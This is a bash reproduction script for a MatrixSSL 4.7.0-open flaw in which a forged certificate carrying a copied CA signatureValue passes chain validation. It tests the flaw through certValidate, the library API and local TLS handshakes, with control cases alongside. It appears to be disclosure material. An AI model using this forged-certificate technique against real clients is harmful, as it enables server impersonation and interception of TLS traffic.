#!/bin/bash
# PoC: MatrixSSL 4.7.0-open accepts a forged certificate whose signatureValue is a
# byte copy of a trusted CA certificate's signatureValue, although the forged
# certificate's issuer matches no trusted certificate.  No CA private key is
# involved: the signature is not a signature of the forged certificate at all.
#
# Usage:
#   MATRIXSSL_SRC=/path/to/matrixssl-4.7.0-open ./repro.sh [all|tool|api|tls|annex]
#
#   MATRIXSSL_SRC   MatrixSSL 4.7.0-open source tree (the last public release).
#                   If the tree has not been built, a copy of it is built in a
#                   temporary directory; the tree itself is not modified.
#   OPENSSL_BIN     optional: OpenSSL 3.x/4.x binary for the TLS server side
#                   (default: "openssl" from PATH; needs s_server -cert_chain).
#   OPENSSL_LD_LIBRARY_PATH   optional LD_LIBRARY_PATH for that binary.
#
# Exit status: 0 if the behaviour is the one described in README.md.
set -u

HERE=$(cd "$(dirname "$0")" && pwd)
CERTS=$HERE/certs
SRC=${MATRIXSSL_SRC:?set MATRIXSSL_SRC to a MatrixSSL 4.7.0-open source tree}
OSSLBIN=${OPENSSL_BIN:-openssl}
OENV=${OPENSSL_LD_LIBRARY_PATH:+LD_LIBRARY_PATH=$OPENSSL_LD_LIBRARY_PATH}
MODE=${1:-all}
NAME=www.rel.example
fail=0

WORK=$(mktemp -d /tmp/matrixssl_poc.XXXXXX) || exit 2
trap 'rm -rf "$WORK"' EXIT

echo "# MatrixSSL signatureValue-copy PoC"
echo "# date:         $(date -u '+%Y-%m-%d %H:%M:%S UTC')"
echo "# MATRIXSSL_SRC: $SRC"
if [ -x "$SRC/matrixssl/test/certValidate" ] && [ -x "$SRC/apps/ssl/client" ] &&
   [ -f "$SRC/matrixssl/libssl_s.a" ] && [ -f "$SRC/crypto/libcrypt_s.a" ] && [ -f "$SRC/core/libcore_s.a" ]; then
    USE=$SRC
    echo "# using the existing build in that tree"
else
    cp -r "$SRC" "$WORK/src" || exit 2
    echo "# building a copy of the tree (make) ..."
    if ! (cd "$WORK/src" && make -j"$(nproc)" >"$WORK/make.log" 2>&1); then
        tail -20 "$WORK/make.log"
        echo "ERROR: build failed (full log: $WORK/make.log)"; keep=1; trap - EXIT; exit 2
    fi
    USE=$WORK/src
fi
CV="$USE/matrixssl/test/certValidate"
CL="$USE/apps/ssl/client"
echo "# certValidate: $CV"
echo "# version:      $(grep -h 'define MATRIXSSL_VERSION' "$USE"/matrixssl/*.h | head -1 | tr -s ' ' | cut -d' ' -f3)"
echo

build() {   # $1 = C source, $2 = output binary
    cc -O1 -o "$2" "$1" -maes -I"$USE/core/config" -I"$USE/core/include" -I"$USE/core/include/sfzcl" \
        -I"$USE/core/osdep/include" -I"$USE" "$USE/matrixssl/libssl_s.a" "$USE/crypto/libcrypt_s.a" \
        "$USE/core/libcore_s.a" -lpthread
}

verdict() { # $1 = case, $2 = observed (PASS/ACCEPTED...), $3 = expected word
    if [ "$2" = "$3" ]; then
        printf '   %-22s %-34s as expected\n' "$1" "$2"
    else
        printf '   %-22s %-34s <- NOT as expected (%s)\n' "$1" "$2" "$3"
        fail=1
    fi
}

cv_result() {   # $1 = chain file -> "PASS" or "FAIL" plus the reason line
    out=$(timeout 30 "$CV" -c "$CERTS/ca.pem" -s "$NAME" "$CERTS/$1" 2>&1)
    last=$(printf '%s\n' "$out" | tail -1 | tr -d ' ')
    if [ "$last" = PASS ]; then
        echo "PASS"
    else
        echo "FAIL ($(printf '%s\n' "$out" | tail -1 | tr -s ' ' | sed 's/^ *//'))"
    fi
}

# case|chain file|server cert|server key|top certificate sent as extra chain|expected
CASES='
leaf_ok|leaf_ok.pem|leaf_ok.pem|leaf_ok.key||PASS
forged_single|forged_single.pem|forged_single.pem|attacker.key||PASS
forged_chain|forged_chain.pem|l2.pem|l2.key|forged_sub.pem|PASS
ctrl_single_realsig|ctrl_single_realsig.pem|ctrl_single_realsig.pem|attacker.key||FAIL
ctrl_chain_realsig|ctrl_chain_realsig.pem|l2.pem|l2.key|ctrl_sub_realsig.pem|FAIL
ctrl_chain_trunc|ctrl_chain_trunc.pem|l2.pem|l2.key|ctrl_sub_trunc.pem|FAIL
ctrl_chain_dnmatch|ctrl_chain_dnmatch.pem|l2.pem|l2.key|ctrl_sub_dnmatch.pem|FAIL
'


if [ "$MODE" = all ] || [ "$MODE" = tool ]; then
    echo "== 1. MatrixSSL's own tool: certValidate -c ca.pem -s $NAME <chain>"
    printf '%-22s %s\n' chain "certValidate"
    while IFS='|' read -r c chain _; do
        [ -z "$c" ] && continue
        printf '%-22s %s\n' "$c" "$(cv_result "$chain")"
    done <<< "$CASES"
    echo
fi

if [ "$MODE" = all ] || [ "$MODE" = api ]; then
    echo "== 2. Library API: matrixValidateCerts() with the same inputs (poc.c)"
    build "$HERE/poc.c" "$WORK/poc" || { echo "compile failed"; exit 2; }
    while IFS='|' read -r c chain _; do
        [ -z "$c" ] && continue
        timeout 30 "$WORK/poc" "$CERTS/ca.pem" "$CERTS/$chain" "$NAME" > "$WORK/poc_$c.out" 2>&1
        rc=$?
        printf '%-22s matrixValidateCerts rc=%d\n' "$c" "$rc"
    done <<< "$CASES"
    echo
    echo "-- full output for forged_chain (the forged top certificate [1]):"
    sed 's/^/   /' "$WORK/poc_forged_chain.out"
    echo
fi

port=$((44000 + $$ % 2000))
start_server() {   # cert key extra-chain tls-version
    port=$((port + 1))
    env ${OENV:+$OENV} "$OSSLBIN" s_server -quiet -www -accept "$port" -cert "$CERTS/$1" -key "$CERTS/$2" \
        ${3:+-cert_chain "$CERTS/$3"} -"$4" </dev/null >/dev/null 2>&1 &
    srv=$!
    i=0
    while [ $i -lt 50 ]; do
        if (exec 3<>"/dev/tcp/127.0.0.1/$port") 2>/dev/null; then break; fi
        i=$((i + 1))
        sleep 0.1
    done
}
stop_server() { kill "$srv" 2>/dev/null; wait "$srv" 2>/dev/null; }

if [ "$MODE" = all ] || [ "$MODE" = tls ]; then
    echo "== 3. TLS: OpenSSL s_server presents the chain; MatrixSSL's own apps/ssl/client validates it (-C ca.pem)"
    echo "   server: $OSSLBIN ($(env ${OENV:+$OENV} "$OSSLBIN" version 2>&1 | head -1))"
    for v in 3 4; do
        echo "-- client -V $v (TLS 1.$((v - 1)))"
        while IFS='|' read -r c chain scert skey extra exp; do
            [ -z "$c" ] && continue
            start_server "$scert" "$skey" "$extra" "tls1_$((v - 1))"
            out=$(cd "$WORK" && timeout 40 "$CL" -C "$CERTS/ca.pem" -s 127.0.0.1 -p "$port" -V "$v" -n 1 -r 0 -b 100 \
                  --server-name "$NAME" </dev/null 2>&1)
            stop_server
            if printf '%s\n' "$out" | grep -q 'SUCCESS: Validated cert'; then
                r="ACCEPTED"
            elif printf '%s\n' "$out" | grep -qi 'error'; then
                r="REJECTED ($(printf '%s\n' "$out" | grep -m1 -i 'error' | tr -s ' ' | cut -c1-60))"
            else
                r="NO-RESULT"
            fi
            printf '   %-22s %s\n' "$c" "$r"
        done <<< "$CASES"
    done
    echo
fi

if [ "$MODE" = all ] || [ "$MODE" = annex ]; then
    echo "== 4. Annex: IPv6 iPAddress SAN matched against the IPv4 expectedName 127.0.0.1 (certValidate -s 127.0.0.1)"
    for c in leaf6_a leaf6_ab leaf6_b leaf4 leaf_dns; do
        out=$(timeout 30 "$CV" -c "$CERTS/ip6/ca.pem" -s 127.0.0.1 "$CERTS/ip6/$c.pem" 2>&1)
        last=$(printf '%s\n' "$out" | tail -1 | tr -s ' ' | cut -c1-70)
        printf '   %-10s %s\n' "$c" "$last"
    done
    echo
fi

if [ "$MODE" = all ] || [ "$MODE" = tool ]; then
    echo "== 5. Expectations (certValidate)"
    while IFS='|' read -r c chain scert skey extra exp; do
        [ -z "$c" ] && continue
        case "$(cv_result "$chain")" in
            PASS) verdict "$c" PASS "$exp" ;;
            *) verdict "$c" FAIL "$exp" ;;
        esac
    done <<< "$CASES"
    echo
    if [ "$fail" -eq 0 ]; then echo "RESULT: reproduced"; else echo "RESULT: not reproduced on this build"; fi
fi
exit "$fail"
